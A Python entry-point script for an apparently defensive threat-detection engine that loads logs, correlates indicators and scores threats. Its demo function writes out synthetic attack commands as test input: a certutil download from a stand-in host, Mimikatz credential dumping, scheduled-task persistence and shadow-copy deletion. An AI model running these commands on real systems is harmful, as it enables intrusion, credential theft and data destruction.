"""
main.py — CLI entry-point for the AEGIS Correlation-Based Threat Detection Engine.

Architecture Flow (9 phases):
  Phase 1: Load raw logs from multiple sources
  Phase 2: Normalize logs to unified schema
  Phase 3: Extract behavioral features (18+ indicator types)
  Phase 4: Generate typed indicators → indicator store
  Phase 5: Correlation engine (rule-based multi-condition matching)
  Phase 6: Scenario engine (multi-stage attack pattern detection)
  Phase 7: Classification engine (dynamic category from config)
  Phase 8: Scoring engine (confidence score + severity)
  Phase 9: Threat generator (console output + threat_report.json)

Usage:
  python main.py
  python main.py --logs /path/to/logs
  python main.py --demo            # inject synthetic logs and self-test
  python main.py --help

Optional flags:
  --logs        One or more paths to log directories or files
  --config-dir  Path to config directory (default: ./config)
  --output      Output report path (default: ./output/threat_report.json)
  --log-level   DEBUG | INFO | WARNING | ERROR (default: INFO)
  --demo        Run with synthetic demo logs to verify detection works
  --min-score   Minimum confidence score to include in report (default: 40)
"""

import argparse
import json
import logging
import sys
import time
from datetime import datetime, timezone
from pathlib import Path

# ── Ensure incident_detection_engine is on the path ──────────────────────────
ROOT = Path(__file__).parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from core.log_loader         import load_logs
from core.normalizer         import normalize
from core.feature_extractor  import extract_features, load_network_context
from core.indicator_engine   import features_to_indicators
from core.indicator_store    import IndicatorStore
from core.correlation_engine import CorrelationEngine
from core.scenario_engine    import ScenarioEngine
from core.classification_engine import ClassificationEngine
from core.scoring_engine     import ScoringEngine
from core.threat_generator   import ThreatGenerator


# ── Banner ────────────────────────────────────────────────────────────────────

BANNER = """
+======================================================================+
|                                                                      |
|   AEGIS -- Cyber Shield                                              |
|   Correlation-Based Threat Detection & Classification Engine         |
|   Incident Response Correlation Engine  v2.0                         |
|                                                                      |
+======================================================================+
"""


# ── Logging ───────────────────────────────────────────────────────────────────

def _setup_logging(level: str) -> None:
    logging.basicConfig(
        level   = getattr(logging, level.upper(), logging.INFO),
        format  = "%(asctime)s  %(levelname)-8s  %(name)s — %(message)s",
        datefmt = "%Y-%m-%d %H:%M:%S",
    )


# ── Demo synthetic logs ───────────────────────────────────────────────────────

def _generate_demo_logs() -> list:
    """
    Generate a set of synthetic log entries that simulate a
    'Credential Theft Attack' scenario. Returns raw dicts.
    """
    base_ts = "2026-03-09T18:00:00"
    host = "WORKSTATION-01"
    user = "jdoe"

    return [
        # Stage 1: PowerShell encoded command
        {
            "timestamp":    base_ts,
            "host":         host,
            "user":         user,
            "source_type":  "process",
            "ProcessName":  "powershell.exe",
            "CommandLine":  "powershell.exe -EncodedCommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAFMAeQBzAHQAZQBtAC4ATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAA=",
            "ComputerName": host,
            "SubjectUserName": user,
            "EventID":      4688,
        },
        # Stage 2: Payload download
        {
            "timestamp":    "2026-03-09T18:03:00",
            "host":         host,
            "user":         user,
            "source_type":  "process",
            "ProcessName":  "certutil.exe",
            "CommandLine":  "certutil.exe -urlcache -split -f http://evil.xyz/payload.exe C:\\Temp\\payload.exe",
            "ComputerName": host,
            "SubjectUserName": user,
            "EventID":      4688,
        },
        # Stage 3a: Registry autorun persistence
        {
            "timestamp":    "2026-03-09T18:05:30",
            "host":         host,
            "user":         user,
            "source_type":  "registry",
            "EventID":      13,
            "TargetObject": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\svcupdate",
            "Details":      "C:\\Temp\\payload.exe",
            "ComputerName": host,
        },
        # Stage 3b: Scheduled task persistence
        {
            "timestamp":    "2026-03-09T18:06:00",
            "host":         host,
            "user":         user,
            "source_type":  "process",
            "ProcessName":  "schtasks.exe",
            "CommandLine":  'schtasks /create /tn "SvcUpdate" /tr "C:\\Temp\\payload.exe" /sc ONLOGON /ru SYSTEM',
            "ComputerName": host,
            "SubjectUserName": user,
            "EventID":      4698,
        },
        # Stage 4: LSASS access
        {
            "timestamp":    "2026-03-09T18:09:00",
            "host":         host,
            "user":         user,
            "source_type":  "windows_event",
            "EventID":      10,
            "TargetImage":  "C:\\Windows\\System32\\lsass.exe",
            "SourceImage":  "C:\\Temp\\payload.exe",
            "GrantedAccess": "0x1010",
            "message":      "Process accessed lsass.exe memory dump attempt",
            "ComputerName": host,
        },
        # Bonus: Mimikatz signature
        {
            "timestamp":    "2026-03-09T18:09:30",
            "host":         host,
            "user":         user,
            "source_type":  "process",
            "ProcessName":  "payload.exe",
            "CommandLine":  "sekurlsa::logonpasswords",
            "ComputerName": host,
            "SubjectUserName": user,
            "EventID":      4688,
        },
        # Extra: shadow copy deletion (ransomware indicator)
        {
            "timestamp":    "2026-03-09T18:15:00",
            "host":         "SERVER-02",
            "user":         "administrator",
            "source_type":  "process",
            "ProcessName":  "cmd.exe",
            "CommandLine":  "vssadmin delete shadows /all /quiet",
            "ComputerName": "SERVER-02",
            "EventID":      4688,
        },
        # Extra: mass file rename (ransomware stage 2)
        {
            "timestamp":    "2026-03-09T18:16:00",
            "host":         "SERVER-02",
            "user":         "administrator",
            "source_type":  "file_activity",
            "EventID":      11,
            "TargetFilename": "C:\\Documents\\report.docx.locked",
            "rename_count": 15,
            "ComputerName": "SERVER-02",
        },
        # Extra: large outbound transfer
        {
            "timestamp":    "2026-03-09T18:20:00",
            "host":         host,
            "user":         user,
            "source_type":  "network",
            "source_ip":    "192.168.1.10",
            "destination_ip": "185.220.101.45",
            "bytes_sent":   52_428_800,
            "dest_port":    443,
            "ComputerName": host,
        },
        # Extra: archive created
        {
            "timestamp":    "2026-03-09T18:18:00",
            "host":         host,
            "user":         user,
            "source_type":  "process",
            "ProcessName":  "7z.exe",
            "CommandLine":  "7z a C:\\Temp\\archive.zip C:\\Documents\\* -p infected",
            "ComputerName": host,
            "SubjectUserName": user,
            "EventID":      4688,
        },
    ]


# ── Pipeline ──────────────────────────────────────────────────────────────────

def run_pipeline(
    logs_dirs:  list,
    config_dir: str,
    output:     str,
    min_score:  float = 40.0,
    demo_mode:  bool  = False,
) -> list:
    """
    Full 9-phase detection pipeline.

    Args:
        logs_dirs:  List of log source paths.
        config_dir: Path to the config directory.
        output:     Path to write the threat report.
        min_score:  Minimum confidence score to include in report.
        demo_mode:  If True, inject synthetic demo logs.

    Returns:
        List of ThreatObject instances.
    """
    logger = logging.getLogger("main")
    t0     = time.perf_counter()
    cfg    = Path(config_dir)

    # ==========================================================================
    # Phase 1: Load raw logs
    # ==========================================================================
    print(f"\n  Phase 1/9  — Loading raw logs...")
    if demo_mode:
        print("  [DEMO] Injecting synthetic log dataset (10 events)...")
        raw_entries = _generate_demo_logs()
    else:
        raw_entries = []
        for log_d in logs_dirs:
            logger.info("Loading from: %s", log_d)
            try:
                entries = load_logs(log_d)
                raw_entries.extend(entries)
                print(f"  [OK] Loaded {len(entries)} entries from {log_d}")
            except Exception as exc:
                logger.warning("Failed to load from %s: %s", log_d, exc)

    if not raw_entries:
        logger.warning("No log entries found — nothing to process.")
        print("  [WARN] No log entries loaded. Exiting pipeline.")
        return []

    print(f"  [OK] Total raw entries: {len(raw_entries)}")

    # ==========================================================================
    # Phase 2: Normalize
    # ==========================================================================
    print(f"  Phase 2/9  — Normalizing logs to unified schema...")
    events  = []
    skipped = 0
    for raw in raw_entries:
        try:
            event = normalize(raw)
            if event:
                events.append(event)
            else:
                skipped += 1
        except Exception as exc:
            logger.debug("Normalize error: %s", exc)
            skipped += 1

    print(f"  [OK] Normalized {len(events)} events ({skipped} skipped)")

    # ==========================================================================
    # Phase 3: Extract behavioral features
    # ==========================================================================
    print(f"  Phase 3/9  — Extracting behavioral features...")

    # Pre-load network context so features can correlate process↔network activity
    _aegis_root = ROOT.parent.parent
    _net_json = str(_aegis_root / "Digital Evidence" / "Network Connections" / "external_connection.json")
    load_network_context(_net_json)

    all_features = []
    for event in events:
        try:
            all_features.extend(extract_features(event))
        except Exception as exc:
            logger.debug("Feature extraction error: %s", exc)

    print(f"  [OK] Extracted {len(all_features)} behavioral features")

    # ==========================================================================
    # Phase 4: Generate typed indicators → indicator store
    # ==========================================================================
    print(f"  Phase 4/9  — Building indicator store...")
    store      = IndicatorStore()
    indicators = features_to_indicators(all_features)
    store.add_many(indicators)
    store.seal()
    stats = store.stats()
    print(f"  [OK] {stats['total_stored']} indicators stored | "
          f"{stats['active_hosts']} host(s) | "
          f"{stats['distinct_types']} indicator type(s)")

    if stats['total_stored'] == 0:
        print("  [WARN] Indicator store is empty — no threats to correlate.")
        return []

    # ==========================================================================
    # Phase 5: Correlation engine
    # ==========================================================================
    print(f"  Phase 5/9  — Running correlation engine...")
    corr_engine = CorrelationEngine(rules_path=str(cfg / "correlation_rules.json"))
    rule_matches = corr_engine.evaluate(store)
    print(f"  [OK] {len(rule_matches)} correlation rule match(es)")

    # ==========================================================================
    # Phase 6: Scenario engine (multi-stage attack detection)
    # ==========================================================================
    print(f"  Phase 6/9  — Detecting multi-stage attack scenarios...")
    sc_engine = ScenarioEngine(scenarios_path=str(cfg / "attack_scenarios.json"))
    scenario_matches = sc_engine.evaluate(store)
    print(f"  [OK] {len(scenario_matches)} scenario match(es)")

    # ==========================================================================
    # Phase 7: Classification engine (dynamic — from config)
    # ==========================================================================
    print(f"  Phase 7/9  — Dynamic threat classification...")
    classifier = ClassificationEngine(mitre_config_path=str(cfg / "mitre_mapping.json"))

    # Classify scenarios first; deduplicate rule matches that are already covered
    scenario_classifications = classifier.classify_scenarios(scenario_matches)

    # Only include rule matches that aren't already covered by a scenario
    covered_rules = {sm.scenario_id for sm in scenario_matches}
    uncovered_rules = [rm for rm in rule_matches]  # Rules always included

    rule_classifications = classifier.classify_rules(uncovered_rules)

    all_classifications = scenario_classifications + rule_classifications
    print(f"  [OK] {len(scenario_classifications)} scenario threat(s) + "
          f"{len(rule_classifications)} rule threat(s) classified")

    # ==========================================================================
    # Phase 8: Scoring engine
    # ==========================================================================
    print(f"  Phase 8/9  — Computing confidence scores and severity...")
    scorer = ScoringEngine(
        scoring_config_path    = str(cfg / "scoring.json"),
        thresholds_config_path = str(cfg / "thresholds.json"),
    )
    scored_threats = scorer.score_threats(all_classifications)

    above_threshold = [s for s in scored_threats if s.confidence_score >= min_score]
    print(f"  [OK] {len(scored_threats)} threats scored | "
          f"{len(above_threshold)} above alert threshold ({min_score})")

    # ==========================================================================
    # Phase 9: Threat generator (output + report)
    # ==========================================================================
    print(f"  Phase 9/9  — Generating threat report...\n")
    generator = ThreatGenerator(
        output_path       = output,
        mitre_config_path = str(cfg / "mitre_mapping.json"),
        min_alert_score   = min_score,
    )
    threat_objects = generator.generate(scored_threats, min_score=min_score)

    elapsed = time.perf_counter() - t0
    print(f"\n  -- Pipeline Complete --------------------------------------------")
    print(f"  Total threats generated : {len(threat_objects)}")
    print(f"  Report saved to         : {output}")
    print(f"  Execution time          : {elapsed:.2f}s")
    print(f"  ----------------------------------------------------------------\n")

    return threat_objects


# ── CLI ───────────────────────────────────────────────────────────────────────

def _parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog        = "main.py",
        description = "AEGIS — Correlation-Based Threat Detection & Classification Engine",
    )
    # Default log paths relative to the AEGIS project root
    # ROOT = classification/incident_detection_engine/  →  ROOT.parent.parent = AEGIS root
    _aegis_root = ROOT.parent.parent
    parser.add_argument(
        "--logs",
        nargs   = "+",
        default = [
            str(_aegis_root / "Digital Evidence" / "Event_Logs_Syslogs" / "event_logs"),
            str(_aegis_root / "Digital Evidence" / "Browser History" / "cache"),
            str(_aegis_root / "Digital Evidence" / "Running Processes" / "cache" / "process_running.json"),
            str(_aegis_root / "Digital Evidence" / "Registry (Windows)" / "cache"),
            str(_aegis_root / "Digital Evidence" / "File System" / "cache"),
        ],
        metavar = "PATH",
        help    = "Path(s) to log directories or files",
    )
    parser.add_argument(
        "--config-dir",
        default = str(ROOT / "config"),
        metavar = "DIR",
        help    = "Config directory (default: ./config)",
    )
    parser.add_argument(
        "--output",
        default = str(ROOT / "output" / "threat_report.json"),
        metavar = "FILE",
        help    = "Output threat report path (default: ./output/threat_report.json)",
    )
    parser.add_argument(
        "--log-level",
        default = "INFO",
        choices = ["DEBUG", "INFO", "WARNING", "ERROR"],
        help    = "Logging verbosity (default: INFO)",
    )
    parser.add_argument(
        "--min-score",
        type    = float,
        default = 40.0,
        metavar = "SCORE",
        help    = "Minimum confidence score to include in report (0–100, default: 40)",
    )
    parser.add_argument(
        "--demo",
        action  = "store_true",
        help    = "Run with synthetic demo logs to verify detection (ignores --logs)",
    )
    return parser.parse_args()


if __name__ == "__main__":
    args = _parse_args()
    _setup_logging(args.log_level)
    print(BANNER)

    try:
        run_pipeline(
            logs_dirs  = args.logs,
            config_dir = args.config_dir,
            output     = args.output,
            min_score  = args.min_score,
            demo_mode  = args.demo,
        )
    except KeyboardInterrupt:
        print("\n  [!] Interrupted by user.")
        sys.exit(0)
    except FileNotFoundError as exc:
        logging.getLogger("main").error("File not found: %s", exc)
        sys.exit(1)
    except Exception as exc:
        logging.getLogger("main").exception("Unexpected error: %s", exc)
        sys.exit(2)
